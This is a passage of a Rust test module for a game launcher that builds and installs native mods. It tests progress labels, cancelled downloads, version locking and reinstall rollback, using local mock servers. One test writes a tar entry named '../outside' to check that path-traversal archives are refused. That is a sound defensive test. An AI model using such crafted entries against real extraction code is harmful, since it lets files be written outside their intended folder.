pub(crate) use super::installation::move_fresh_folder;
use super::pipeline::pipeline;
use super::*;
use crate::instances;
use horizon_platform::world::nbt::{self, Limits, Tag};

fn write_registry_report(resources: &Path) {
    fs::write(resources.join("registries.json"), "{}").unwrap();
}

#[test]
fn nothing_to_build_says_so() {
    assert!(!Failed::Nothing.to_string().is_empty());
}

#[test]
fn the_window_says_build_steps_in_player_words() {
    let rust = Step::Rust(0.42).shown();
    assert!(!rust.contains("Rust") && !rust.contains('%'), "{rust}");
    assert!(!Step::Tool.shown().contains("mixins"));
    assert!(!Step::Mixins.shown().contains("mixins"));
    // A step already in plain words reads the same in both.
    let done = Step::Done {
        secs: 41,
        profile: Profile::Optimized,
        plan: Plan::Prebuilt,
    };
    assert_eq!(done.shown(), done.label());
}

/// Tweakeroo's functions are copied and patched in the middle of the compile, for most of a
/// minute: each step says so, and the bar neither goes back nor claims a number.
#[test]
fn patching_the_games_functions_keeps_the_build_stage() {
    let steps = [
        Step::PrebuiltMods(None),
        Step::Tool,
        Step::Source("0123456789abcdef".into()),
        Step::Mixins,
        Step::PrebuiltMods(None),
    ];
    for step in &steps {
        let progress = step.progress();
        assert_eq!((progress.stage, progress.fraction), (Stage::Compile, None));
    }
    assert_eq!(
        steps.map(|step| step.shown()),
        [
            "Building mods",
            "Getting the mod tools ready",
            "Getting ready to build",
            "Preparing your mods",
            "Building mods",
        ]
    );
}

/// The tries to find the mod that stops a build say so, and don't claim how far they are.
#[test]
fn finding_the_mod_that_stops_the_build_is_said_without_a_number() {
    let progress = Step::Finding.progress();
    assert_eq!((progress.stage, progress.fraction), (Stage::Compile, None));
    let said = "Finding the mod that stops the build";
    assert_eq!([Step::Finding.shown(), Step::Finding.label()], [said, said]);
}

/// A stop during a source's unpack ends it before the next file, as a cancelled build
/// (#19300).
#[test]
fn a_stopped_source_unpack_writes_no_further_file() {
    let folder = tempfile::tempdir().unwrap();
    let mut archive = tar::Builder::new(Vec::new());
    for path in ["top/one", "top/two"] {
        let mut header = tar::Header::new_gnu();
        header.set_size(1);
        header.set_mode(0o644);
        header.set_cksum();
        archive.append_data(&mut header, path, &b"x"[..]).unwrap();
    }
    let bytes = archive.into_inner().unwrap();
    let asked = std::cell::Cell::new(0);
    let stop = || {
        asked.set(asked.get() + 1);
        match asked.get() > 1 {
            true => Err(CANCELLED.to_string()),
            false => Ok(()),
        }
    };
    let result = unpack_source(bytes.as_slice(), folder.path(), &stop);
    assert_eq!(result.unwrap_err(), CANCELLED);
    assert!(folder.path().join("top/one").is_file());
    assert!(!folder.path().join("top/two").exists());
}

/// A stop during a downloaded archive's unpack removes what was unpacked of it (#19300).
#[test]
fn a_stopped_archive_download_keeps_no_partial_folder() {
    let mut archive = tar::Builder::new(flate2::write::GzEncoder::new(
        Vec::new(),
        flate2::Compression::fast(),
    ));
    for path in ["top/one", "top/two"] {
        let mut header = tar::Header::new_gnu();
        header.set_size(1);
        header.set_mode(0o644);
        header.set_cksum();
        archive.append_data(&mut header, path, &b"x"[..]).unwrap();
    }
    let body = archive.into_inner().unwrap().finish().unwrap();
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let url = format!("http://{}/source.tar.gz", listener.local_addr().unwrap());
    std::thread::spawn(move || {
        while let Ok((mut stream, _)) = listener.accept() {
            let _ = stream.read(&mut [0; 4096]);
            let _ = write!(
                stream,
                "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                body.len()
            );
            let _ = stream.write_all(&body);
        }
    });
    let folder = tempfile::tempdir().unwrap();
    let partial = folder.path().join(".source.partial");
    let asked = std::cell::Cell::new(0);
    // Asked once before the download, then before each entry: stops at the second entry
    // (and is asked once more after the cleanup).
    let stop = || {
        asked.set(asked.get() + 1);
        match asked.get() > 2 {
            true => Err(CANCELLED.to_string()),
            false => Ok(()),
        }
    };
    let result = unpack_archive_until(&url, &partial, u64::MAX, &stop);
    assert_eq!(result.unwrap_err(), CANCELLED);
    assert_eq!(asked.get(), 4);
    assert!(!partial.exists());
}

/// A request that fails while Stop is pending ends as the stop, with no partial folder
/// (#19300).
#[test]
fn a_failed_request_while_stopping_ends_as_the_stop() {
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let url = format!("http://{}/source.tar.gz", listener.local_addr().unwrap());
    std::thread::spawn(move || {
        while let Ok((mut stream, _)) = listener.accept() {
            let _ = stream.read(&mut [0; 4096]);
            let _ = write!(
                stream,
                "HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
            );
        }
    });
    let folder = tempfile::tempdir().unwrap();
    let partial = folder.path().join(".source.partial");
    let asked = std::cell::Cell::new(0);
    // Stop is pressed once the request is under way.
    let stop = || {
        asked.set(asked.get() + 1);
        match asked.get() > 1 {
            true => Err(CANCELLED.to_string()),
            false => Ok(()),
        }
    };
    let result = unpack_archive_until(&url, &partial, u64::MAX, &stop);
    assert_eq!(result.unwrap_err(), CANCELLED);
    assert!(!partial.exists());
}

#[test]
fn source_archive_escape_is_refused_without_writing_outside() {
    let folder = tempfile::tempdir().unwrap();
    let mut header = tar::Header::new_gnu();
    header.set_size(1);
    header.set_mode(0o644);
    header.as_mut_bytes()[..10].copy_from_slice(b"../outside");
    header.set_cksum();
    let mut archive = tar::Builder::new(Vec::new());
    archive.append(&header, &b"x"[..]).unwrap();
    let bytes = archive.into_inner().unwrap();
    let inside = folder.path().join("inside");
    fs::create_dir(&inside).unwrap();
    assert!(unpack_source(bytes.as_slice(), &inside, &|| Ok(())).is_err());
    assert!(!folder.path().join("outside").exists());
}

/// Whether this is the copy of the test `name` that runs in a launcher home of its own (the
/// version folders are the process's). Run from the test harness, it starts that copy and
/// waits for it to pass.
pub(crate) fn in_own_home(name: &str) -> bool {
    if std::env::var_os("HORIZON_OWN_HOME_TEST").is_some() {
        return true;
    }
    let home = tempfile::tempdir().unwrap();
    let status = Command::new(std::env::current_exe().unwrap())
        .args(["--include-ignored", "--exact", name])
        .env("HORIZON_OWN_HOME_TEST", "1")
        .env("HORIZON_LAUNCHER_HOME", home.path().join("launcher"))
        .env("HORIZON_HOME", home.path().join("home"))
        .env("XDG_DATA_HOME", home.path().join("data"))
        .env("XDG_CONFIG_HOME", home.path().join("config"))
        .env("HORIZON_LAUNCHER_NO_SELF_UPDATE", "1")
        .status()
        .unwrap();
    assert!(status.success());
    false
}

const FILES: [&str; 4] = [
    "horizon-ctl",
    "horizon-prepare",
    "horizon-server",
    "research-lock.json",
];
/// A release archive as GitHub serves it, every file saying which install it came from.
fn archive(install: &str) -> (Vec<u8>, String) {
    let mut archive = Vec::new();
    let mut tar = tar::Builder::new(flate2::write::GzEncoder::new(
        &mut archive,
        flate2::Compression::fast(),
    ));
    for name in FILES.iter().copied().chain([backend::CLIENT]) {
        let mut header = tar::Header::new_gnu();
        header.set_size(install.len() as u64);
        header.set_mode(0o755);
        header.set_cksum();
        tar.append_data(
            &mut header,
            format!("horizon-linux-x86_64/{name}"),
            install.as_bytes(),
        )
        .unwrap();
    }
    tar.into_inner().unwrap().finish().unwrap();
    let sha256: String =
        sha2::Digest::finalize(<sha2::Sha256 as sha2::Digest>::new_with_prefix(&archive))
            .iter()
            .map(|b| format!("{b:02x}"))
            .collect();
    (archive, sha256)
}
/// `tag` installed by the launcher's own install, from a local server.
pub(crate) fn install_release(tag: &str, install: &str) -> Result<(), String> {
    let (body, sha256) = archive(install);
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let pinned = backend::Pinned {
        bases: vec![format!(
            "http://{}/{{tag}}/{{file}}",
            listener.local_addr().unwrap()
        )],
        tag: tag.into(),
        name: "horizon-linux-x86_64.tar.gz".into(),
        sha256,
        size: Some(body.len() as u64),
    };
    let server = std::thread::spawn(move || {
        let (mut stream, _) = listener.accept().unwrap();
        let _ = std::io::Read::read(&mut stream, &mut [0; 4096]);
        write!(
            stream,
            "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
            body.len()
        )
        .unwrap();
        stream.write_all(&body).unwrap();
    });
    let installed = backend::install_as(tag, &pinned, None, |_| {});
    server.join().unwrap();
    installed
}

/// Sets this thread's [`backend::installation::STEP`] hook.
pub(crate) fn on_step(hook: impl FnMut(&str) -> Result<(), String> + 'static) {
    backend::installation::STEP.with(|h| *h.borrow_mut() = Some(Box::new(hook)));
}

/// The files of `target` that a build copies from its base, in the build's folder `built`.
fn carried(built: &Path, target: Target) -> Vec<PathBuf> {
    FILES
        .iter()
        .filter(|n| carried_over(std::ffi::OsStr::new(n), target))
        .map(|n| built.join(n))
        .collect()
}

/// `copy` (a build of `base`, returning the files it copied) paused after its first copied
/// entry while `base` is installed again with other files: the reinstall reaches the version
/// lock and waits there until the copy is done. Every copied file is the first install's, and
/// the base is the second's afterwards.
fn reinstall_waits_for(
    base: &'static str,
    copy: impl FnOnce() -> Result<Vec<PathBuf>, String> + Send + 'static,
) {
    install_release(base, "first").unwrap();
    let (copying, paused) = std::sync::mpsc::channel();
    let (resume, resumed) = std::sync::mpsc::channel::<()>();
    let build = std::thread::spawn(move || {
        let mut first = true;
        on_step(move |step| {
            if step == "copied" && std::mem::take(&mut first) {
                copying.send(()).unwrap();
                resumed.recv().unwrap();
            }
            Ok(())
        });
        copy()
    });
    paused.recv().unwrap();
    let (steps, reached) = std::sync::mpsc::channel();
    let reinstall = std::thread::spawn(move || {
        on_step(move |step| {
            let _ = steps.send(step.to_owned());
            Ok(())
        });
        install_release(base, "second")
    });
    while reached.recv().unwrap() != "lock" {}
    assert_eq!(
        reached.recv_timeout(std::time::Duration::from_millis(500)),
        Err(std::sync::mpsc::RecvTimeoutError::Timeout),
        "the reinstall took the version lock while the build copied the base"
    );
    resume.send(()).unwrap();
    let copied = build.join().unwrap().unwrap();
    reinstall.join().unwrap().unwrap();
    assert!(!copied.is_empty());
    for file in copied {
        assert_eq!(
            fs::read_to_string(&file).unwrap(),
            "first",
            "{}",
            file.display()
        );
    }
    assert_eq!(
        fs::read_to_string(backend::version_dir(base).join("horizon-ctl")).unwrap(),
        "second"
    );
}

/// A reinstall of a native build's base waits at the version lock while the build copies it.
#[test]
fn a_reinstall_of_the_base_waits_for_a_build_copying_it() {
    if !in_own_home("native_mods::tests::a_reinstall_of_the_base_waits_for_a_build_copying_it") {
        return;
    }
    let binary = dir("copy-lock").join("built");
    fs::write(&binary, b"native game").unwrap();
    let base = "v2026.12.01";
    reinstall_waits_for(base, move || {
        let native = "native-copy-lock";
        let about =
            serde_json::json!({"base": base, "horizon": "0".repeat(40), "target": "server"});
        install(
            base,
            native,
            Target::Server,
            &binary,
            &[],
            &about,
            &[],
            &|_| {},
        )?;
        Ok(carried(&Target::Server.directory(native), Target::Server))
    });
}

/// The same for an imported build (`build_import`), which copies its base too.
#[test]
fn a_reinstall_of_the_base_waits_for_an_import_copying_it() {
    if !in_own_home("native_mods::tests::a_reinstall_of_the_base_waits_for_an_import_copying_it") {
        return;
    }
    let base = "v2026.12.05";
    reinstall_waits_for(base, move || {
        let versions = backend::version_dir(base).parent().unwrap().to_path_buf();
        let tag = crate::build_import::install_in(&versions, base, b"game", "game", "2026-12-07")?;
        Ok(carried(&versions.join(tag), Target::Client))
    });
}

/// A reinstall whose new folder can't be moved in leaves the old one whole and complete, and a
/// build waiting at the version lock meanwhile copies it.
#[test]
fn a_reinstall_that_cant_move_in_keeps_the_old_version() {
    if !in_own_home("native_mods::tests::a_reinstall_that_cant_move_in_keeps_the_old_version") {
        return;
    }
    let base = "v2026.12.04";
    install_release(base, "first").unwrap();
    let (moving, paused) = std::sync::mpsc::channel();
    let (resume, resumed) = std::sync::mpsc::channel::<()>();
    let reinstall = std::thread::spawn(move || {
        on_step(move |step| match step {
            "rename" => {
                moving.send(()).unwrap();
                resumed.recv().unwrap();
                Err("could not move in".into())
            }
            _ => Ok(()),
        });
        install_release(base, "second")
    });
    paused.recv().unwrap();
    let binary = dir("move-in").join("built");
    fs::write(&binary, b"native game").unwrap();
    let (waiting, at_lock) = std::sync::mpsc::channel();
    let native = "native-move-in";
    let build = std::thread::spawn(move || {
        on_step(move |step| {
            if step == "lock" {
                let _ = waiting.send(());
            }
            Ok(())
        });
        let about =
            serde_json::json!({"base": base, "horizon": "0".repeat(40), "target": "server"});
        install(
            base,
            native,
            Target::Server,
            &binary,
            &[],
            &about,
            &[],
            &|_| {},
        )
    });
    at_lock.recv().unwrap();
    resume.send(()).unwrap();
    assert_eq!(reinstall.join().unwrap(), Err("could not move in".into()));
    build.join().unwrap().unwrap();
    let installed = backend::version_dir(base);
    assert!(installed.join(backend::COMPLETE).is_file());
    for file in carried(&installed, Target::Client) {
        assert_eq!(
            fs::read_to_string(&file).unwrap(),
            "first",
            "{}",
            file.display()
        );
    }
    for file in carried(&Target::Server.directory(native), Target::Server) {
        assert_eq!(
            fs::read_to_string(&file).unwrap(),
            "first",
            "{}",
            file.display()
        );
    }
}

/// A reinstall that can neither move its new folder in nor put the old one back keeps the old
/// version whole in its staging folder, and the error names it.
#[test]
fn a_reinstall_that_fails_to_publish_restores_the_old_version() {
    if !in_own_home(
        "native_mods::tests::a_reinstall_that_fails_to_publish_restores_the_old_version",
    ) {
        return;
    }
    let tag = "v2026.12.10";
    install_release(tag, "first").unwrap();
    on_step(|step| {
        if step == "publish" {
            return Err("publish failed".into());
        }
        Ok(())
    });
    let error = install_release(tag, "second").unwrap_err();
    on_step(|_| Ok(()));
    assert!(error.contains("publish failed"), "{error}");
    assert!(
        backend::is_installed(tag),
        "the old version is installed again"
    );
    let target = backend::version_dir(tag);
    for name in FILES {
        assert_eq!(
            fs::read_to_string(target.join(name)).unwrap(),
            "first",
            "{name}"
        );
    }
}

#[test]
fn a_reinstall_that_cant_put_the_old_version_back_keeps_it() {
    if !in_own_home("native_mods::tests::a_reinstall_that_cant_put_the_old_version_back_keeps_it") {
        return;
    }
    let tag = "v2026.12.08";
    install_release(tag, "first").unwrap();
    let target = backend::version_dir(tag);
    let in_the_way = target.join("in the way");
    on_step(move |step| {
        if step == "rename" {
            // In the way of the new folder and of the old one's way back.
            fs::create_dir_all(&in_the_way).unwrap();
        }
        Ok(())
    });
    let error = install_release(tag, "second").unwrap_err();
    on_step(|_| Ok(()));
    let root = target.parent().unwrap();
    let kept = fs::read_dir(root)
        .unwrap()
        .flatten()
        .map(|e| e.path().join("replaced"))
        .find(|kept| kept.is_dir())
        .expect("the old version is kept");
    assert!(error.contains(&kept.display().to_string()), "{error}");
    for name in FILES {
        assert_eq!(
            fs::read_to_string(kept.join(name)).unwrap(),
            "first",
            "{name}"
        );
    }
}

/// An old version a killed install moved aside (and never put back) stays through the next
/// install's sweep, and goes once the tag is installed again.
#[test]
fn a_sweep_keeps_an_old_version_a_killed_install_moved_aside() {
    if !in_own_home("native_mods::tests::a_sweep_keeps_an_old_version_a_killed_install_moved_aside")
    {
        return;
    }
    let tag = "v2026.12.09";
    install_release(tag, "first").unwrap();
    let target = backend::version_dir(tag);
    let killed = target
        .parent()
        .unwrap()
        .join(format!(".{tag}.partial-killed"));
    fs::create_dir_all(&killed).unwrap();
    fs::write(killed.join(".lock"), b"").unwrap();
    move_fresh_folder(&target, &killed.join("replaced"));
    install_release(tag, "second").unwrap();
    let kept = killed.join("replaced/horizon-ctl");
    assert_eq!(fs::read_to_string(kept).unwrap(), "first");
    install_release(tag, "third").unwrap();
    assert!(
        !killed.exists(),
        "it stays after the tag is installed again"
    );
}

/// An install stages in a folder made new, never in one that is there already: another
/// install's folder, under the name every install once shared or under its own name with its
/// lock held, is left as it is. A killed install's folder (its lock free) is removed.
#[test]
fn an_install_never_stages_in_a_folder_already_there() {
    if !in_own_home("native_mods::tests::an_install_never_stages_in_a_folder_already_there") {
        return;
    }
    let tag = "v2026.12.03";
    let root = backend::version_dir(tag).parent().unwrap().to_path_buf();
    let [shared, live, killed] =
        ["", "-live", "-killed"].map(|end| root.join(format!(".{tag}.partial{end}")));
    for folder in [&shared, &live, &killed] {
        fs::create_dir_all(folder).unwrap();
        fs::write(folder.join("download"), b"another install's").unwrap();
        fs::write(folder.join(".lock"), b"").unwrap();
    }
    let held = fs::File::open(live.join(".lock")).unwrap();
    held.lock().unwrap();
    install_release(tag, "first").unwrap();
    drop(held);
    assert_eq!(
        fs::read_to_string(backend::version_dir(tag).join("horizon-ctl")).unwrap(),
        "first"
    );
    for kept in [&shared, &live] {
        assert_eq!(
            fs::read(kept.join("download")).unwrap(),
            b"another install's"
        );
    }
    assert!(!killed.exists(), "a killed install's folder stays");
}

/// Two builds of one version each stage in a folder of their own: a build paused in its copy
/// while another build of the version runs whole still installs.
#[test]
fn two_builds_of_a_version_each_stage_their_own() {
    if !in_own_home("native_mods::tests::two_builds_of_a_version_each_stage_their_own") {
        return;
    }
    let base = "v2026.12.06";
    install_release(base, "first").unwrap();
    let binary = dir("two-builds").join("built");
    fs::write(&binary, b"native game").unwrap();
    let native = "native-two-builds";
    let build = move || {
        let about =
            serde_json::json!({"base": base, "horizon": "0".repeat(40), "target": "server"});
        install(
            base,
            native,
            Target::Server,
            &binary,
            &[],
            &about,
            &[],
            &|_| {},
        )
    };
    let (copying, paused) = std::sync::mpsc::channel();
    let (resume, resumed) = std::sync::mpsc::channel::<()>();
    let first = std::thread::spawn({
        let build = build.clone();
        move || {
            let mut once = true;
            on_step(move |step| {
                if step == "copied" && std::mem::take(&mut once) {
                    copying.send(()).unwrap();
                    resumed.recv().unwrap();
                }
                Ok(())
            });
            build()
        }
    });
    paused.recv().unwrap();
    build().unwrap();
    resume.send(()).unwrap();
    first.join().unwrap().unwrap();
    for file in carried(&Target::Server.directory(native), Target::Server) {
        assert_eq!(
            fs::read_to_string(&file).unwrap(),
            "first",
            "{}",
            file.display()
        );
    }
}

/// Two installs of one tag each unpack the download they checked: the first is paused once its
/// download is checked, the second downloads other files meanwhile, and the first still
/// installs its own files, then the second its own.
#[test]
fn two_installs_of_a_tag_each_unpack_their_own_download() {
    if !in_own_home("native_mods::tests::two_installs_of_a_tag_each_unpack_their_own_download") {
        return;
    }
    let tag = "v2026.12.02";
    let paused_install = |install: &'static str| {
        let (checked, paused) = std::sync::mpsc::channel();
        let (resume, resumed) = std::sync::mpsc::channel::<()>();
        let installing = std::thread::spawn(move || {
            on_step(move |step| {
                if step == "downloaded" {
                    checked.send(()).unwrap();
                    resumed.recv().unwrap();
                }
                Ok(())
            });
            install_release(tag, install)
        });
        paused.recv().unwrap();
        (resume, installing)
    };
    let (resume_first, first) = paused_install("first");
    let (resume_second, second) = paused_install("second");
    resume_first.send(()).unwrap();
    first.join().unwrap().unwrap();
    let installed = backend::version_dir(tag);
    assert_eq!(
        fs::read_to_string(installed.join("horizon-ctl")).unwrap(),
        "first"
    );
    resume_second.send(()).unwrap();
    second.join().unwrap().unwrap();
    assert_eq!(
        fs::read_to_string(installed.join("horizon-ctl")).unwrap(),
        "second"
    );
}

/// The player's route, from a fresh data folder with nothing registered by hand: the
/// launcher's own install of a release, a native build on it, then an update to a newer
/// release and a switch to it. The native build reads its base's resources throughout.
#[test]
fn a_native_build_starts_from_a_release_the_launcher_installed() {
    use std::net::TcpListener;
    if std::env::var_os("HORIZON_PLAYER_FLOW_CHILD").is_none() {
        let home = tempfile::tempdir().unwrap();
        let status = Command::new(std::env::current_exe().unwrap())
            .args([
                "--include-ignored",
                "--exact",
                "native_mods::tests::a_native_build_starts_from_a_release_the_launcher_installed",
            ])
            .env("HORIZON_PLAYER_FLOW_CHILD", "1")
            .env("HORIZON_LAUNCHER_HOME", home.path().join("launcher"))
            .env("HORIZON_HOME", home.path().join("home"))
            .env("XDG_DATA_HOME", home.path().join("data"))
            .env("XDG_CONFIG_HOME", home.path().join("config"))
            .env("HORIZON_LAUNCHER_NO_SELF_UPDATE", "1")
            .status()
            .unwrap();
        assert!(status.success());
        return;
    }
    // A release archive as GitHub serves it: one top folder holding the game.
    let mut archive = Vec::new();
    {
        let mut tar = tar::Builder::new(flate2::write::GzEncoder::new(
            &mut archive,
            flate2::Compression::fast(),
        ));
        let game = b"release game";
        let mut header = tar::Header::new_gnu();
        header.set_size(game.len() as u64);
        header.set_mode(0o755);
        header.set_cksum();
        tar.append_data(
            &mut header,
            format!("horizon-linux-x86_64/{}", backend::CLIENT),
            &game[..],
        )
        .unwrap();
        tar.into_inner().unwrap().finish().unwrap();
    }
    let sha256: String =
        sha2::Digest::finalize(<sha2::Sha256 as sha2::Digest>::new_with_prefix(&archive))
            .iter()
            .map(|b| format!("{b:02x}"))
            .collect();
    let install_release = |tag: &str| {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let listener_addr = listener.local_addr().unwrap();
        let body = archive.clone();
        let server = std::thread::spawn(move || {
            let (mut stream, _) = listener.accept().unwrap();
            let mut request = [0; 4096];
            let _ = std::io::Read::read(&mut stream, &mut request);
            write!(
                stream,
                "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                body.len()
            )
            .unwrap();
            stream.write_all(&body).unwrap();
        });
        let pinned = backend::Pinned {
            bases: vec![format!("http://{}/{{tag}}/{{file}}", listener_addr)],
            tag: tag.into(),
            name: "horizon-linux-x86_64.tar.gz".into(),
            sha256: sha256.clone(),
            size: Some(archive.len() as u64),
        };
        backend::install_as(tag, &pinned, None, |_| {}).unwrap();
        server.join().unwrap();
        // `horizon-launcher prepare` writes the resources from the player's own Minecraft.
        let resources = backend::resources(tag);
        fs::create_dir_all(&resources).unwrap();
        fs::write(resources.join("horizon-resources.json"), b"{}").unwrap();
        write_registry_report(&resources);
    };
    let (old, new) = ("v2026.11.01", "v2026.11.02");
    // (a) A fresh install: the release is the build's base, chosen as the launcher chooses.
    install_release(old);
    let base = base_for(None, &backend::installed(), false).unwrap();
    assert_eq!(base, old);
    let binary = dir("player-flow").join("built");
    fs::write(&binary, b"native game").unwrap();
    let native = "native-player-flow";
    install(
        &base,
        native,
        Target::Client,
        &binary,
        &[],
        &serde_json::json!({"base": base, "horizon": "0".repeat(40), "target": "client"}),
        &[],
        &|_| {},
    )
    .unwrap();
    backend::need_prepared(native).unwrap();
    assert_eq!(backend::resources(native), backend::resources(old));
    // (b) An update: a newer release arrives, and a rebuild with `update` moves to it. The
    // build made before it still plays, on the base it was made from, which stays installed.
    install_release(new);
    assert_eq!(
        base_for(Some(native), &backend::installed(), true).as_deref(),
        Some(new)
    );
    assert_eq!(
        update_for(native, &backend::installed()).as_deref(),
        Some(new)
    );
    backend::need_prepared(native).unwrap();
    // Windows counts a version as running while another program holds one of its executables
    // for itself. Something did so for a moment right after the install, once on CI, so wait
    // that out: the refusal checked here is the native build's.
    let mut refused = backend::remove_version(old).unwrap_err();
    for _ in 0..50 {
        if refused.contains(native) {
            break;
        }
        std::thread::sleep(std::time::Duration::from_millis(200));
        refused = backend::remove_version(old).unwrap_err();
    }
    assert!(refused.contains(native), "{refused}");
    // (c) Switching the selected version leaves the build and its base as they are.
    let mut settings = backend::Settings::load();
    settings.selected = Some(new.into());
    settings.save().unwrap();
    backend::need_prepared(native).unwrap();
    assert_eq!(backend::resources(native), backend::resources(old));
}

#[test]
fn isolation_keeps_cancellation_exact_after_a_retry() {
    let _guard = scratch_state();
    let mut attempts = 0;
    let result = isolated(
        |skip| {
            attempts += 1;
            if skip.is_empty() {
                return Err(Failed::Mods {
                    left: vec![LeftOut {
                        id: "broken".into(),
                        version: "1.0.0".into(),
                        why: isolate::Why::OtherVersion,
                    }],
                    error: "compiler failure".into(),
                    compiling: true,
                    grouped: false,
                });
            }
            assert_eq!(skip[0].id, "broken");
            Err(Failed::Other(CANCELLED.into()))
        },
        &|_| {},
    );
    assert_eq!(String::from(result.unwrap_err()), CANCELLED);
    assert_eq!(attempts, 2);
}

/// #18469: a folder with no mods says so instead of failing with an empty message; once
/// mods were left out, the error keeps naming them and the diagnostic that left them out.
#[test]
fn isolation_says_why_nothing_was_built() {
    let _guard = scratch_state();
    let result = isolated(|_| Err(Failed::Nothing), &|_| {});
    assert!(matches!(result, Err(Failed::Nothing)), "{result:?}");
    let result = isolated(
        |skip| {
            if !skip.is_empty() {
                return Err(Failed::Nothing);
            }
            Err(Failed::Mods {
                left: vec![LeftOut {
                    id: "broken".into(),
                    version: "1.0.0".into(),
                    why: isolate::Why::OtherVersion,
                }],
                error: "compiler failure".into(),
                compiling: true,
                grouped: false,
            })
        },
        &|_| {},
    );
    let error = String::from(result.unwrap_err());
    assert!(error.contains("broken"), "{error}");
    assert!(error.ends_with("compiler failure"), "{error}");
}

/// A build of the mod `left` on the stock game `base`, kept from earlier, that left it out: the
/// folder with the mod and the build's version.
fn kept_build(base: &str, left: &LeftOut) -> (PathBuf, String) {
    let resources = backend::resources(base);
    fs::create_dir_all(&resources).unwrap();
    fs::write(resources.join("horizon-resources.json"), "{}").unwrap();
    write_registry_report(&resources);
    let game = backend::version_dir(base);
    fs::write(game.join(".installed"), "").unwrap();
    fs::write(
        game.join("developer.json"),
        serde_json::json!({"revision": A}).to_string(),
    )
    .unwrap();
    if cfg!(windows) {
        fs::copy(std::env::current_exe().unwrap(), game.join(backend::CLIENT)).unwrap();
    }
    let folder = dir(&format!("{base}-mods"));
    write_native(&folder.join("earshot"), "earshot", A, MIXINS_REV);
    fs::write(
        folder.join("earshot/Cargo.toml"),
        "[package]\nname='earshot'\nversion='0.3.0'\n[dependencies]\nhorizon-mod-api={path='.horizon/sdk/api/crates/horizon-mod-api'}\n",
    )
    .unwrap();
    let input = bundle_in(&folder.join("earshot")).unwrap().unwrap();
    let platform = platform_for_game(base).unwrap();
    let key = format!("{}:{base}", platform.cache_key().unwrap_or_default());
    let version = version_for(
        A,
        MIXINS_REV,
        Profile::Optimized,
        Target::Client,
        Some(&key),
        None,
        std::slice::from_ref(&input),
    )
    .unwrap();
    let out = backend::version_dir(&version);
    fs::create_dir_all(&out).unwrap();
    fs::write(out.join(".installed"), "").unwrap();
    fs::write(out.join(backend::CLIENT), "stock game").unwrap();
    fs::write(
        out.join("native-mods.json"),
        serde_json::json!({
            "base": base,
            "horizon": A,
            "target": "client",
            "left_out": [left.to_json()],
        })
        .to_string(),
    )
    .unwrap();
    (folder, version)
}

/// Saves a world `name` with the mod `id` into the game folder `home`.
pub(crate) fn save_world(home: &Path, name: &str, id: &str) {
    let world = home.join("saves").join(name);
    fs::create_dir_all(&world).unwrap();
    let record = Tag::compound([
        ("ModId", Tag::String(id.into())),
        ("ModVersion", Tag::String("1.0.0".into())),
    ]);
    let level = Tag::compound([
        (
            "Data",
            Tag::compound([("LevelName", Tag::String(name.into()))]),
        ),
        (
            "fml",
            Tag::compound([("LoadingModList", Tag::List(vec![record]))]),
        ),
    ]);
    let bytes = nbt::write_named(
        &nbt::NamedTag {
            name: "".into(),
            tag: level,
        },
        Limits::default(),
    )
    .unwrap();
    fs::write(world.join("level.dat"), bytes).unwrap();
}

#[test]
fn a_native_build_needs_a_complete_world_inventory_only_when_leaving_mods_out() {
    let home = tempfile::tempdir().unwrap();
    let home = home.path();
    let guard = |left: &[LeftOut]| guard_worlds(home, left, &[], "next", &BackUp::All, &|_| {});
    let left = [LeftOut {
        id: "greeter".into(),
        version: "1".into(),
        why: isolate::Why::Unfit("changed".into()),
    }];
    guard(&left).unwrap();
    let saves = home.join("saves");
    fs::write(&saves, b"not a directory").unwrap();
    guard(&[]).unwrap();
    assert!(matches!(guard(&left), Err(Failed::Other(why)) if why.contains("saves")));
    fs::remove_file(&saves).unwrap();
    fs::create_dir_all(saves.join("unrelated")).unwrap();
    fs::write(saves.join("notes.txt"), b"notes").unwrap();
    guard(&left).unwrap();

    save_world(home, "Home", "greeter");
    let old = saves.join("Home/level.dat_old");
    fs::create_dir(&old).unwrap();
    assert!(matches!(guard(&left), Err(Failed::Other(why)) if why.contains("level.dat_old")));
    assert!(!home.join("backups").exists());
}

#[test]
fn only_a_trial_dropped_after_a_failed_start_asks_about_its_worlds() {
    if !in_own_home(
        "native_mods::tests::only_a_trial_dropped_after_a_failed_start_asks_about_its_worlds",
    ) {
        return;
    }
    let _guard = scratch_state();
    let _offline = Operation::with(Err("offline".into()));
    backend::Settings::load().allow_native_mods().unwrap();
    trust_native_code();
    let base = "developer-tried";
    let unused = LeftOut {
        id: "earshot".into(),
        version: "0.3.0".into(),
        why: isolate::Why::OtherVersion,
    };
    let (folder, version) = kept_build(base, &unused);
    let instance = instances::selected();
    fs::create_dir_all(instance.home.join(INSTALLED)).unwrap();
    install_hmod(&folder.join("earshot"), &instance.home, "earshot", "");
    crate::browser::java::set_enabled(&instance.home, "earshot", true).unwrap();
    let sha = crate::native_status::digest_of_mod(&instance.home, "earshot").unwrap();
    // The kept build has the mod, as one that was only tried.
    let record = serde_json::json!({
        "base": base, "horizon": A, "target": "client", "rules": RULES,
        "external_source": false, "trial_build": true, "left_out": [],
        "mods": [{"id": "earshot", "version": "0.3.0", "sha256": sha, "trial": true}],
    });
    fs::write(
        backend::version_dir(&version).join("native-mods.json"),
        record.to_string(),
    )
    .unwrap();
    save_world(&instance.home, "Lake", "earshot");
    let build = |instance: &Instance, back_up| {
        trust_native_code();
        build_installed(
            base,
            instance,
            None,
            Asked {
                caller: Caller::Window,
                back_up,
                diagnostics: Diagnostics::default(),
            },
            |_| {},
            |_| false,
        )
    };
    // Nothing is left out: no question, no backup, and the instance plays the build.
    assert_eq!(build(&instance, BackUp::Ask).unwrap(), version);
    let backups = instance.home.join("backups");
    assert!(!backups.exists());
    let played = instances::find_id(&instance.id).unwrap();
    assert_eq!(played.version.as_deref(), Some(&*version));

    // The game refuses the mod at startup: the retry without it asks before it builds or
    // moves the instance.
    let failed = Recovery::read(&played.id, &version, &record, Some("earshot")).unwrap();
